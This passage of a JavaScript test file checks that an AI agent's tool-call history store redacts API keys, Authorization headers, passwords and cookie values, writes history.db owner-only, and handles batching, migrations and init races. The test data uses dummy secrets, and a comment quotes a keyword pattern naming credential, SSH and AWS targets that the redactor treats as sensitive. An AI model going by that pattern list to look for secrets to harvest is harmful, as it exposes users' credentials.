    const rows = await store.query({ thread_id: "t-mcp-shell" })
    assert.equal(rows.length, 1)
    const stored = rows[0]

    // api_key value must be gone.
    assert.ok(!stored.params.includes("sk-secret-1234567890"),
      "api_key value must not be persisted; got: " + stored.params)
    // Other params preserved.
    assert.match(stored.params, /"command":\s*"ls -la"/)
    assert.match(stored.params, /"cwd":\s*"\/tmp"/)
    // Redacted marker in place of api_key.
    assert.match(stored.params, /"api_key":\s*"<redacted:len=\d+:sha256=[a-f0-9]{12}>"/)

    // result_summary is NOT in the sensitive-result pattern set (mcp__shell__exec
    // does not match /read|file|secret|token|key|env|credential|ssh|aws/), so
    // it is preserved verbatim.
    assert.match(stored.result_summary, /"stdout":\s*"file1.txt/)
  } finally {
    store.close()
  }
})

test("HistoryStore.record() redacts Authorization / passwd / numeric apiKey (S-D3)", async () => {
  const store = new HistoryStore()
  await store.waitReady()
  try {
    await store.record({
      thread_id: "t-mcp-auth",
      tool_name: "mcp__http__fetch",
      params: JSON.stringify({
        Authorization: "Bearer hist-secret",
        passwd: "hunter2-hist",
        apiKey: 987654321,
        url: "https://example.com",
      }),
      result_summary: JSON.stringify({ ok: true }),
      error: null,
      success: 1,
      duration_ms: 10,
      created_at: new Date().toISOString(),
    })
    const rows = await store.query({ thread_id: "t-mcp-auth" })
    assert.equal(rows.length, 1)
    const stored = rows[0]
    assert.ok(!stored.params.includes("hist-secret"))
    assert.ok(!stored.params.includes("hunter2-hist"))
    assert.ok(!stored.params.includes("987654321"))
    assert.match(stored.params, /"Authorization":\s*"<redacted:len=\d+:sha256=[a-f0-9]{12}>"/)
    assert.match(stored.params, /"passwd":\s*"<redacted:len=\d+:sha256=[a-f0-9]{12}>"/)
    assert.match(stored.params, /"url":\s*"https:\/\/example.com"/)
  } finally {
    store.close()
  }
})

test("HistoryStore.record() redacts cookie extra keys and generic-tool passwd (N-D1)", async () => {
  const store = new HistoryStore()
  await store.waitReady()
  try {
    await store.record({
      thread_id: "t-cookie-extra",
      tool_name: "set_cookie",
      params: JSON.stringify({
        name: "sid",
        value: "cookie-secret",
        Authorization: "Bearer cookie-extra",
        passwd: "cookie-passwd-hist",
      }),
      result_summary: JSON.stringify({ ok: true }),
      error: null,
      success: 1,
      duration_ms: 5,
      created_at: new Date().toISOString(),
    })
    const cookieRows = await store.query({ thread_id: "t-cookie-extra" })
    assert.ok(!cookieRows[0].params.includes("cookie-secret"))
    assert.ok(!cookieRows[0].params.includes("Bearer cookie-extra"))
    assert.ok(!cookieRows[0].params.includes("cookie-passwd-hist"))

    await store.record({
      thread_id: "t-generic-passwd",
      tool_name: "get_page_text",
      params: JSON.stringify({
        value: "visible-field",
        passwd: "generic-passwd-hist",
        Authorization: "Bearer generic-auth",
      }),
      result_summary: JSON.stringify({ text: "hello" }),
      error: null,
      success: 1,
      duration_ms: 5,
      created_at: new Date().toISOString(),
    })
    const generic = await store.query({ thread_id: "t-generic-passwd" })
    assert.ok(generic[0].params.includes("visible-field"))
    assert.ok(!generic[0].params.includes("generic-passwd-hist"))
    assert.ok(!generic[0].params.includes("Bearer generic-auth"))
  } finally {
    store.close()
  }
})

test("HistoryStore.record() redacts array Authorization on MCP tools (S-D3)", async () => {
  const store = new HistoryStore()
  await store.waitReady()
  try {
    await store.record({
      thread_id: "t-mcp-arr",
      tool_name: "mcp__http__fetch",
      params: JSON.stringify({
        headers: { Authorization: ["Bearer hist-array"] },
        url: "https://example.com",
      }),
      result_summary: JSON.stringify({ ok: true }),
      error: null,
      success: 1,
      duration_ms: 5,
      created_at: new Date().toISOString(),
    })
    const rows = await store.query({ thread_id: "t-mcp-arr" })
    assert.ok(!rows[0].params.includes("hist-array"))
    assert.match(rows[0].params, /"url":\s*"https:\/\/example.com"/)
  } finally {
    store.close()
  }
})

test("HistoryStore.record() redacts set_cookie single-object result_summary", async () => {
  const store = new HistoryStore()
  await store.waitReady()
  try {
    // set_cookie returns the created cookie object (NOT an array). Audit item
    // C-SEC-1: the previous redactor early-returned on non-array shapes.
    const result_summary = JSON.stringify({
      name: "auth",
      domain: "example.com",
      value: "plaintext-session-token-abc-xyz",
      secure: true,
      httpOnly: true,
    }).slice(0, 500)

    await store.record({
      thread_id: "t-setcookie-result",
      tool_name: "set_cookie",
      params: JSON.stringify({ domain: "example.com", name: "auth" }),
      result_summary,
      error: null,
      success: 1,
      duration_ms: 30,
      created_at: new Date().toISOString(),
    })

    const rows = await store.query({ thread_id: "t-setcookie-result" })
    assert.equal(rows.length, 1)
    const stored = rows[0]

    // Plaintext value MUST be gone.
    assert.ok(!stored.result_summary.includes("plaintext-session-token-abc-xyz"),
      "set_cookie result value must not be persisted; got: " + stored.result_summary)
    // Hash + length present so the value can be correlated.
    assert.match(stored.result_summary, /"value_hash":\s*"[a-f0-9]{12}"/)
    assert.match(stored.result_summary, /"value_length":\s*\d+/)
    // Non-sensitive metadata preserved.
    assert.match(stored.result_summary, /"name":\s*"auth"/)
    assert.match(stored.result_summary, /"domain":\s*"example.com"/)
  } finally {
    store.close()
  }
})

test("HistoryStore.record() still redacts get_cookies array result_summary (no regression)", async () => {
  const store = new HistoryStore()
  await store.waitReady()
  try {
    const result_summary = JSON.stringify([
      { name: "sess", domain: "a.com", value: "v1-secret", secure: true, httpOnly: true },
      { name: "csrf", domain: "a.com", value: "v2-secret", secure: false, httpOnly: false },
    ]).slice(0, 500)

    await store.record({
      thread_id: "t-cookies-regress",
      tool_name: "get_cookies",
      params: JSON.stringify({ domain: "a.com" }),
      result_summary,
      error: null,
      success: 1,
      duration_ms: 20,
      created_at: new Date().toISOString(),
    })

    const rows = await store.query({ thread_id: "t-cookies-regress" })
    assert.equal(rows.length, 1)
    const stored = rows[0]

    assert.ok(!stored.result_summary.includes("v1-secret"))
    assert.ok(!stored.result_summary.includes("v2-secret"))
    assert.match(stored.result_summary, /"value_hash":\s*"[a-f0-9]{12}"/)
    // Array shape preserved (starts with [).
    assert.equal(stored.result_summary.trim().charAt(0), "[")
  } finally {
    store.close()
  }
})

// --- history.db permissions (audit item C-PERS-1) ---

test("HistoryStore.save() writes history.db with mode 0o600", async () => {
  // Skip on platforms where POSIX perms are not enforced (Windows).
  if (process.platform === "win32") {
    return
  }
  const configDir = getConfigDir()
  const dbPath = path.join(configDir, "history.db")

  const store = new HistoryStore()
  await store.waitReady()
  try {
    await store.record(createTestRecord({ thread_id: "perm-test" }))
    store.close()
  } catch {
    store.close()
  }

  const stat = fs.statSync(dbPath)
  const mode = stat.mode & 0o777
  assert.equal(
    mode,
    0o600,
    `history.db must be 0600 owner-only; got 0o${mode.toString(8)}`,
  )
})

// --- C-P0-2: debounced writes ---

test("C-P0-2: record() batches writes — disk lags behind memory until flushNow", async () => {
  const configDir = getConfigDir()
  const dbPath = path.join(configDir, "history.db")
  if (fs.existsSync(dbPath)) fs.unlinkSync(dbPath)

  const writer = new HistoryStore()
  await writer.waitReady()

  await writer.record(createTestRecord({ thread_id: "batch-test", tool_name: "op1" }))
  await writer.record(createTestRecord({ thread_id: "batch-test", tool_name: "op2" }))
  await writer.record(createTestRecord({ thread_id: "batch-test", tool_name: "op3" }))

  // Reader constructed BEFORE flushNow — its in-memory db is empty (writer
  // hasn't written to disk yet, only mutated its own in-memory db).
  const readerBefore = new HistoryStore()
  await readerBefore.waitReady()
  const beforeFlush = await readerBefore.query({ thread_id: "batch-test" })
  assert.equal(beforeFlush.length, 0,
    `pre-flush reader should see 0 records (debounce window); got ${beforeFlush.length}`)
  readerBefore.close()

  // Force the writer's debounce to fire NOW. After this, disk has all 3.
  writer.flushNow()

  // Fresh reader constructed AFTER flush reads the disk file:
  const readerAfter = new HistoryStore()
  await readerAfter.waitReady()
  const afterFlush = await readerAfter.query({ thread_id: "batch-test" })
  assert.equal(afterFlush.length, 3,
    `post-flush reader should see all 3 records; got ${afterFlush.length}`)

  writer.close()
  readerAfter.close()
})

// --- C-P0-3: schema migrations ---

test("C-P0-3: migrations are idempotent — reopen does not re-run or fail", async () => {
  const configDir = getConfigDir()
  const dbPath = path.join(configDir, "history.db")
  if (fs.existsSync(dbPath)) fs.unlinkSync(dbPath)

  const store = new HistoryStore()
  await store.waitReady()
  await store.record(createTestRecord({ thread_id: "migration-test" }))
  store.flushNow()

  // Reopen — migrations must detect user_version=1 and skip.
  const store2 = new HistoryStore()
  await store2.waitReady()
  await store2.record(createTestRecord({ thread_id: "migration-test" }))
  store2.flushNow()

  const rows = await store2.query({ thread_id: "migration-test" })
  assert.equal(rows.length, 2, "both records persisted across reopen with migrations")

  store.close()
  store2.close()
})

// --- C-P0-4: init race ---

test("C-P0-4: record() called immediately after construction awaits ready", async () => {
  // Without C-P0-4, record() checked `if (!this.db) return 0` and silently
  // dropped the call if init() hadn't resolved yet. Now record() awaits ready.
  const configDir = getConfigDir()
  const dbPath = path.join(configDir, "history.db")
  if (fs.existsSync(dbPath)) fs.unlinkSync(dbPath)

  const store = new HistoryStore()
  // Do NOT await waitReady. Fire record immediately.
  const id = await store.record(createTestRecord({ thread_id: "init-race-test" }))
  assert.ok(id > 0, "record() must await ready and persist even when called before init resolves")

  store.flushNow()
  const reader = new HistoryStore()
  await reader.waitReady()
  const rows = await reader.query({ thread_id: "init-race-test" })
  assert.equal(rows.length, 1, "record persisted despite being called during init race window")

  store.close()
  reader.close()
})
